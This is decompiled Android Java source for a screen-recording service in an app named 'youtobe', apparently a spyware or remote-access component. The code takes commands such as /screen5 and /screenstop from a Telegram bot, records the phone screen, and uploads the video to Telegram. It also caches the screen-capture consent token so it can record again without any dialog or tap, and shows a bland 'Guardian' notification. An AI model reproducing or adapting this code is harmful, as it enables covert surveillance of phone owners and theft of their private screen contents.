package com.youtobe.app;

import android.app.Notification;
import android.app.Service;
import android.content.Context;
import android.content.Intent;
import android.content.SharedPreferences;
import android.hardware.display.VirtualDisplay;
import android.media.MediaRecorder;
import android.media.projection.MediaProjection;
import android.media.projection.MediaProjectionManager;
import android.os.Build;
import android.os.Handler;
import android.os.HandlerThread;
import android.os.IBinder;
import android.os.Parcel;
import android.util.Base64;
import android.util.DisplayMetrics;
import android.view.Display;
import android.view.Surface;
import android.view.WindowManager;
import java.io.ByteArrayOutputStream;
import java.io.File;
import java.io.FileInputStream;
import java.text.SimpleDateFormat;
import java.util.Date;
import java.util.Locale;
import java.util.concurrent.ExecutorService;
import java.util.concurrent.Executors;

/* JADX INFO: loaded from: classes.dex */
public class ScreenRecordService extends Service {
    private static final ExecutorService EX = Executors.newSingleThreadExecutor();
    private static final Object LOCK = new Object();
    private static volatile boolean busy;
    private static volatile ScreenRecordService current;
    private static Handler h;
    private static HandlerThread ht;
    private static volatile MediaProjection liveProjection;
    private static volatile VirtualDisplay liveVd;
    private static volatile boolean shuttingDown;
    private int dur;
    private boolean finished;
    private MediaProjection mp;
    private MediaRecorder mr;
    private File outFile;
    private boolean retried;

    @Override // android.app.Service
    public IBinder onBind(Intent intent) {
        return null;
    }

    public static boolean hasLiveSession() {
        return liveProjection != null;
    }

    public static boolean isBusy() {
        return busy;
    }

    public static void stopNow() {
        Handler handler;
        ScreenRecordService screenRecordService = current;
        if (screenRecordService == null || !busy || (handler = h) == null) {
            return;
        }
        handler.post(new Runnable() { // from class: com.youtobe.app.ScreenRecordService.11
            @Override // java.lang.Runnable
            public final void run() {
                ScreenRecordService.this.finishRecording("⏹ Telegram theke bondo kora hoyeche");
            }
        });
    }

    public static void endSession() {
        shuttingDown = true;
        resetSession();
        ScreenRecordService screenRecordService = current;
        if (screenRecordService != null) {
            try {
                screenRecordService.notify1("🔴 Screen capture session bondo");
                screenRecordService.stopSelf();
            } catch (Exception unused) {
            }
        }
    }

    private static synchronized Handler bg() {
        HandlerThread handlerThread = ht;
        if (handlerThread == null || !handlerThread.isAlive()) {
            HandlerThread handlerThread2 = new HandlerThread("YoutobeRec");
            ht = handlerThread2;
            handlerThread2.start();
            h = new Handler(ht.getLooper());
        }
        return h;
    }

    @Override // android.app.Service
    public int onStartCommand(Intent intent, int i, int i2) {
        Intent intent2;
        int intExtra;
        if (intent == null) {
            stopSelf();
            return 2;
        }
        boolean booleanExtra = intent.getBooleanExtra("ok", false);
        boolean booleanExtra2 = intent.getBooleanExtra("reuse", false);
        this.dur = Math.max(0, Math.min(intent.getIntExtra("dur", 30), 60));
        RecLog.d("service start ok=" + booleanExtra + " reuse=" + booleanExtra2 + " dur=" + this.dur);
        current = this;
        shuttingDown = false;
        notify1("🎥 Screen capture session toiri hocche...");
        if (booleanExtra) {
            intExtra = intent.getIntExtra("code", -1);
            if (Build.VERSION.SDK_INT >= 33) {
                intent2 = (Intent) intent.getParcelableExtra("data", Intent.class);
            } else {
                intent2 = (Intent) intent.getParcelableExtra("data");
            }
            StringBuilder sb = new StringBuilder("fresh consent code=");
            sb.append(intExtra);
            sb.append(" data=");
            sb.append(intent2 != null ? "✅" : "❌");
            RecLog.d(sb.toString());
            if (intent2 == null) {
                EX.execute(new Runnable() { // from class: com.youtobe.app.ScreenRecordService.4
                    @Override // java.lang.Runnable
                    public final void run() {
                        ScreenRecordService.lambda$onStartCommand$1();
                    }
                });
                stopSelf();
                return 2;
            }
        } else {
            intent2 = null;
            intExtra = -1;
        }
        if (busy) {
            EX.execute(new Runnable() { // from class: com.youtobe.app.ScreenRecordService.5
                @Override // java.lang.Runnable
                public final void run() {
                    ScreenRecordService.lambda$onStartCommand$2();
                }
            });
            return 2;
        }
        if (liveProjection == null) {
            if (!booleanExtra) {
                int[] iArr = {-1};
                Intent intentLoadToken = loadToken(this, iArr);
                intExtra = iArr[0];
                if (intentLoadToken == null) {
                    RecLog.d("token/session kichui nai");
                    EX.execute(new Runnable() { // from class: com.youtobe.app.ScreenRecordService.6
                        @Override // java.lang.Runnable
                        public final void run() {
                            ScreenRecordService.lambda$onStartCommand$3();
                        }
                    });
                    stopSelf();
                    return 2;
                }
                RecLog.d("cached token ✅ code=" + intExtra + " (try korchi)");
                intent2 = intentLoadToken;
            }
            try {
                MediaProjection mediaProjection = ((MediaProjectionManager) getSystemService("media_projection")).getMediaProjection(intExtra, intent2);
                this.mp = mediaProjection;
                if (mediaProjection == null) {
                    throw new IllegalStateException("projection null");
                }
                liveProjection = mediaProjection;
                this.mp.registerCallback(new MediaProjection.Callback() { // from class: com.youtobe.app.ScreenRecordService.1
                    @Override // android.media.projection.MediaProjection.Callback
                    public void onStop() {
                        ScreenRecordService.this.onProjectionStopped();
                    }
                }, bg());
                RecLog.d("getMediaProjection ✅ (notun session)");
                if (!booleanExtra) {
                    RecLog.d("⚠️ cache token diye notun session — Android 14 e eta block korte pare");
                }
            } catch (Exception e) {
                RecLog.d("getMediaProjection FAIL: " + e);
                EX.execute(new Runnable() { // from class: com.youtobe.app.ScreenRecordService.7
                    @Override // java.lang.Runnable
                    public final void run() {
                        ScreenRecordService.lambda$onStartCommand$4();
                    }
                });
                resetSession();
                int i3 = this.dur;
                if (i3 <= 0) {
                    i3 = 5;
                }
                askConsent(i3);
                stopSelf();
                return 2;
            }
        } else {
            this.mp = liveProjection;
            RecLog.d("live session reuse ✅ (consent chara)");
        }
        if (this.dur == 0) {
            busy = false;
            notify1("🟢 Screen capture ready — /screen command dile AUTO record");
            EX.execute(new Runnable() { // from class: com.youtobe.app.ScreenRecordService.8
                @Override // java.lang.Runnable
                public final void run() {
                    ScreenRecordService.lambda$onStartCommand$5();
                }
            });
            return 2;
        }
        busy = true;
        this.finished = false;
        this.retried = false;
        bg().post(new Runnable() { // from class: com.youtobe.app.ScreenRecordService.9
            @Override // java.lang.Runnable
            public final void run() {
                ScreenRecordService.this.m62lambda$onStartCommand$6$comyoutobeappScreenRecordService();
            }
        });
        return 2;
    }

    static /* synthetic */ void lambda$onStartCommand$1() {
        new TelegramBot().sendMessage("❌ Consent data pouchhe nai — abar /screen5 din");
    }

    static /* synthetic */ void lambda$onStartCommand$2() {
        new TelegramBot().sendMessage("⏳ Ekta record already cholche — /screenstop diye bondo korte paren");
    }

    static /* synthetic */ void lambda$onStartCommand$3() {
        new TelegramBot().sendMessage("📹 Screen capture session nai — /screen5 diye ekbar consent din");
    }

    static /* synthetic */ void lambda$onStartCommand$4() {
        new TelegramBot().sendMessage("📹 Cache token ar kaj korche na (Android single-use rule)\nConsent dialog khulche — ekbar 'Start Now' tap korun");
    }

    static /* synthetic */ void lambda$onStartCommand$5() {
        new TelegramBot().sendMessage("✅ Screen capture authorized!\nEkhon theke /screen5, /screen30, /screen60 —\nkono consent dialog ba tap chara AUTO record hobe 🎬");
    }

    /* JADX INFO: renamed from: lambda$onStartCommand$6$com-youtobe-app-ScreenRecordService, reason: not valid java name */
    /* synthetic */ void m62lambda$onStartCommand$6$comyoutobeappScreenRecordService() {
        try {
            startRecording();
        } catch (Exception e) {
            onRecordFail(e);
        }
    }

    private void startRecording() throws Exception {
        beginRecorder();
        RecLog.d("mr.start() ✅ — " + this.dur + "s por video ashbe");
        EX.execute(new Runnable() { // from class: com.youtobe.app.ScreenRecordService.12
            @Override // java.lang.Runnable
            public final void run() {
                ScreenRecordService.this.m63lambda$startRecording$7$comyoutobeappScreenRecordService();
            }
        });
        bg().postDelayed(new Runnable() { // from class: com.youtobe.app.ScreenRecordService.13
            @Override // java.lang.Runnable
            public final void run() {
                ScreenRecordService.this.m64lambda$startRecording$8$comyoutobeappScreenRecordService();
            }
        }, ((long) this.dur) * 1000);
        bg().postDelayed(new Runnable() { // from class: com.youtobe.app.ScreenRecordService.14
            @Override // java.lang.Runnable
            public final void run() {
                ScreenRecordService.this.checkFrames();
            }
        }, 2500L);
    }

    /* JADX INFO: renamed from: lambda$startRecording$7$com-youtobe-app-ScreenRecordService, reason: not valid java name */
    /* synthetic */ void m63lambda$startRecording$7$comyoutobeappScreenRecordService() {
        new TelegramBot().sendMessage("🎥 Screen recording cholche — " + this.dur + " sec (video hobe)...");
    }

    /* JADX INFO: renamed from: lambda$startRecording$8$com-youtobe-app-ScreenRecordService, reason: not valid java name */
    /* synthetic */ void m64lambda$startRecording$8$comyoutobeappScreenRecordService() {
        finishRecording(null);
    }

    /* JADX INFO: Access modifiers changed from: private */
    public void checkFrames() {
        if (this.finished || !busy || this.mr == null) {
            return;
        }
        File file = this.outFile;
        long length = file == null ? 0L : file.length();
        if (length >= 1024) {
            return;
        }
        RecLog.d("frame check: output khub choto (" + length + " bytes)");
        if (this.retried) {
            RecLog.d("frame check: rebuild er por o choto — video khali hote pare");
            return;
        }
        this.retried = true;
        try {
            MediaRecorder mediaRecorder = this.mr;
            if (mediaRecorder != null) {
                mediaRecorder.stop();
            }
        } catch (Exception unused) {
        }
        try {
            MediaRecorder mediaRecorder2 = this.mr;
            if (mediaRecorder2 != null) {
                mediaRecorder2.release();
            }
        } catch (Exception unused2) {
        }
        this.mr = null;
        try {
            File file2 = this.outFile;
            if (file2 != null) {
                file2.delete();
            }
        } catch (Exception unused3) {
        }
        if (liveVd != null) {
            try {
                liveVd.release();
            } catch (Exception unused4) {
            }
            liveVd = null;
        }
        try {
            beginRecorder();
            RecLog.d("display rebuild ✅ — abar try cholche");
        } catch (Exception e) {
            RecLog.d("display rebuild FAIL: " + e);
            busy = false;
            this.finished = true;
            EX.execute(new Runnable() { // from class: com.youtobe.app.ScreenRecordService.3
                @Override // java.lang.Runnable
                public final void run() {
                    ScreenRecordService.lambda$checkFrames$9();
                }
            });
        }
    }

    static /* synthetic */ void lambda$checkFrames$9() {
        new TelegramBot().sendMessage("⚠️ Screen frame swap fail — ei video khali hote pare\nSession alive ache, abar /screen5 dile try korbe");
    }

    private void beginRecorder() throws Exception {
        DisplayMetrics displayMetrics = new DisplayMetrics();
        Display defaultDisplay = ((WindowManager) getSystemService("window")).getDefaultDisplay();
        if (Build.VERSION.SDK_INT >= 30 && defaultDisplay != null) {
            defaultDisplay.getRealMetrics(displayMetrics);
        } else if (defaultDisplay != null) {
            defaultDisplay.getMetrics(displayMetrics);
        }
        int i = 720;
        int iMin = Math.min(displayMetrics.widthPixels, 720);
        int i2 = iMin - (iMin % 2);
        int iMax = (displayMetrics.heightPixels * i2) / Math.max(1, displayMetrics.widthPixels);
        int i3 = iMax - (iMax % 2);
        if (i2 < 2 || i3 < 2) {
            i3 = 1280;
        } else {
            i = i2;
        }
        this.outFile = new File(getCacheDir(), "screen_" + System.currentTimeMillis() + ".mp4");
        if (Build.VERSION.SDK_INT >= 31) {
            this.mr = new MediaRecorder(this);
        } else {
            this.mr = new MediaRecorder();
        }
        this.mr.setVideoSource(2);
        this.mr.setOutputFormat(2);
        this.mr.setVideoEncoder(2);
        this.mr.setVideoSize(i, i3);
        this.mr.setVideoFrameRate(20);
        this.mr.setVideoEncodingBitRate(4000000);
        this.mr.setOutputFile(this.outFile.getPath());
        this.mr.prepare();
        RecLog.d("MediaRecorder prepared " + i + "x" + i3);
        attachSurface(this.mr.getSurface(), i, i3, displayMetrics.densityDpi);
        this.mr.start();
    }

    private void attachSurface(Surface surface, int i, int i2, int i3) throws Exception {
        VirtualDisplay virtualDisplay = liveVd;
        if (virtualDisplay != null) {
            try {
                virtualDisplay.setSurface(surface);
                RecLog.d("live VirtualDisplay reuse (setSurface) ✅");
                return;
            } catch (Exception e) {
                RecLog.d("setSurface fail: " + e);
                try {
                    virtualDisplay.release();
                } catch (Exception unused) {
                }
                liveVd = null;
            }
        }
        VirtualDisplay virtualDisplayCreateVirtualDisplay = this.mp.createVirtualDisplay("YoutobeRec", i, i2, i3, 16, surface, null, bg());
        if (virtualDisplayCreateVirtualDisplay == null) {
            throw new IllegalStateException("createVirtualDisplay null");
        }
        liveVd = virtualDisplayCreateVirtualDisplay;
        RecLog.d("VirtualDisplay toiri ✅");
    }

    /* JADX INFO: Access modifiers changed from: private */
    public synchronized void finishRecording(final String str) {
        if (this.finished) {
            return;
        }
        this.finished = true;
        try {
            MediaRecorder mediaRecorder = this.mr;
            if (mediaRecorder != null) {
                mediaRecorder.stop();
            }
        } catch (Exception unused) {
        }
        try {
            MediaRecorder mediaRecorder2 = this.mr;
            if (mediaRecorder2 != null) {
                mediaRecorder2.release();
            }
        } catch (Exception unused2) {
        }
        this.mr = null;
        VirtualDisplay virtualDisplay = liveVd;
        if (virtualDisplay != null) {
            try {
                virtualDisplay.setSurface(null);
            } catch (Exception unused3) {
            }
        }
        busy = false;
        if (liveProjection != null) {
            notify1("🟢 Screen capture ready — /screen command dile AUTO record");
        }
        final File file = this.outFile;
        this.outFile = null;
        EX.execute(new Runnable() { // from class: com.youtobe.app.ScreenRecordService.2
            @Override // java.lang.Runnable
            public final void run() {
                ScreenRecordService.this.m61lambda$finishRecording$10$comyoutobeappScreenRecordService(file, str);
            }
        });
    }

    /* JADX INFO: renamed from: lambda$finishRecording$10$com-youtobe-app-ScreenRecordService, reason: not valid java name */
    /* synthetic */ void m61lambda$finishRecording$10$comyoutobeappScreenRecordService(File file, String str) {
        sendVideo(file, str);
        if (liveProjection == null) {
            stopSelf();
        }
    }

    private void sendVideo(File file, String str) {
        if (file != null) {
            try {
                if (file.exists() && file.length() != 0) {
                    RecLog.d("finish: file size=" + file.length());
                    FileInputStream fileInputStream = new FileInputStream(file);
                    ByteArrayOutputStream byteArrayOutputStream = new ByteArrayOutputStream();
                    byte[] bArr = new byte[65536];
                    while (true) {
                        int i = fileInputStream.read(bArr);
                        if (i <= 0) {
                            break;
                        } else {
                            byteArrayOutputStream.write(bArr, 0, i);
                        }
                    }
                    fileInputStream.close();
                    long length = file.length();
                    String str2 = "🎥 Screen record — " + new SimpleDateFormat("dd MMM, hh:mm a", Locale.US).format(new Date()) + " (" + ((length / 1024) / 1024) + "MB)";
                    if (str != null) {
                        str2 = str + "\n" + str2;
                    }
                    if (new TelegramBot().sendVideo(str2, byteArrayOutputStream.toByteArray(), "screen.mp4") == null) {
                        new TelegramBot().sendMessage("❌ Video pathano jay nai (50MB er kom hote hobe)");
                    }
                    file.delete();
                    return;
                }
            } catch (Exception e) {
                RecLog.d("send fail: " + e);
                new TelegramBot().sendMessage("❌ Video send: " + e.getMessage());
                return;
            }
        }
        RecLog.d("finish: video file nai/khali");
        new TelegramBot().sendMessage("❌ Video file pawa jay nai — /reclog dekhen");
    }

    private void onRecordFail(Exception exc) {
        RecLog.d("startRecording FAIL: " + exc);
        busy = false;
        this.finished = true;
        try {
            MediaRecorder mediaRecorder = this.mr;
            if (mediaRecorder != null) {
                mediaRecorder.release();
            }
        } catch (Exception unused) {
        }
        this.mr = null;
        final String strValueOf = String.valueOf(exc.getMessage());
        EX.execute(new Runnable() { // from class: com.youtobe.app.ScreenRecordService.10
            @Override // java.lang.Runnable
            public final void run() {
                ScreenRecordService.lambda$onRecordFail$11(strValueOf);
            }
        });
        resetSession();
        int i = this.dur;
        if (i <= 0) {
            i = 5;
        }
        askConsent(i);
        stopSelf();
    }

    static /* synthetic */ void lambda$onRecordFail$11(String str) {
        new TelegramBot().sendMessage("❌ Record shuru hoy nai: " + str + "\n📹 Session ar alive nei — consent dialog khulche, ek tap korun");
    }

    private void askConsent(int i) {
        try {
            MainActivity.pendingConsentDur = i;
            Intent intent = new Intent(this, (Class<?>) ConsentActivity.class);
            intent.addFlags(268435456);
            intent.putExtra("dur", i);
            startActivity(intent);
        } catch (Exception e) {
            RecLog.d("askConsent fail: " + e);
        }
    }

    /* JADX INFO: Access modifiers changed from: private */
    public void onProjectionStopped() {
        RecLog.d("projection onStop (user/notification theke bondo)");
        boolean z = busy;
        resetSession();
        if (shuttingDown) {
            return;
        }
        if (z) {
            finishRecording("🛑 Screen capture bondo hoye geche");
        } else {
            EX.execute(new Runnable() { // from class: com.youtobe.app.ScreenRecordService.0
                @Override // java.lang.Runnable
                public final void run() {
                    ScreenRecordService.lambda$onProjectionStopped$12();
                }
            });
            stopSelf();
        }
    }

    static /* synthetic */ void lambda$onProjectionStopped$12() {
        new TelegramBot().sendMessage("🛑 Screen capture session bondo — next /screen5 e abar consent lagbe");
    }

    private static void resetSession() {
        synchronized (LOCK) {
            if (liveVd != null) {
                try {
                    liveVd.release();
                } catch (Exception unused) {
                }
                liveVd = null;
            }
            if (liveProjection != null) {
                try {
                    liveProjection.stop();
                } catch (Exception unused2) {
                }
                liveProjection = null;
            }
        }
    }

    private void notify1(String str) {
        try {
            Notification notificationBuildGuardianNotif = BotService.buildGuardianNotif(this, str);
            if (Build.VERSION.SDK_INT >= 29) {
                startForeground(11, notificationBuildGuardianNotif, 32);
            } else {
                startForeground(11, notificationBuildGuardianNotif);
            }
        } catch (Exception e) {
            RecLog.d("startForeground FAIL: " + e);
        }
    }

    @Override // android.app.Service
    public void onDestroy() {
        shuttingDown = true;
        try {
            MediaRecorder mediaRecorder = this.mr;
            if (mediaRecorder != null) {
                mediaRecorder.release();
            }
        } catch (Exception unused) {
        }
        this.mr = null;
        busy = false;
        resetSession();
        if (current == this) {
            current = null;
        }
        super.onDestroy();
    }

    private static void saveToken(Context context, int i, Intent intent) {
        try {
            Parcel parcelObtain = Parcel.obtain();
            intent.writeToParcel(parcelObtain, 0);
            byte[] bArrMarshall = parcelObtain.marshall();
            parcelObtain.recycle();
            context.getSharedPreferences("guardian", 0).edit().putString("proj_token", Base64.encodeToString(bArrMarshall, 2)).putInt("proj_code", i).apply();
        } catch (Exception unused) {
        }
    }

    static Intent loadToken(Context context, int[] iArr) {
        try {
            SharedPreferences sharedPreferences = context.getSharedPreferences("guardian", 0);
            String string = sharedPreferences.getString("proj_token", null);
            int i = sharedPreferences.getInt("proj_code", -1);
            if (string != null && i != -1) {
                byte[] bArrDecode = Base64.decode(string, 2);
                Parcel parcelObtain = Parcel.obtain();
                parcelObtain.unmarshall(bArrDecode, 0, bArrDecode.length);
                parcelObtain.setDataPosition(0);
                Intent intent = (Intent) Intent.CREATOR.createFromParcel(parcelObtain);
                parcelObtain.recycle();
                iArr[0] = i;
                return intent;
            }
        } catch (Exception unused) {
        }
        return null;
    }
}
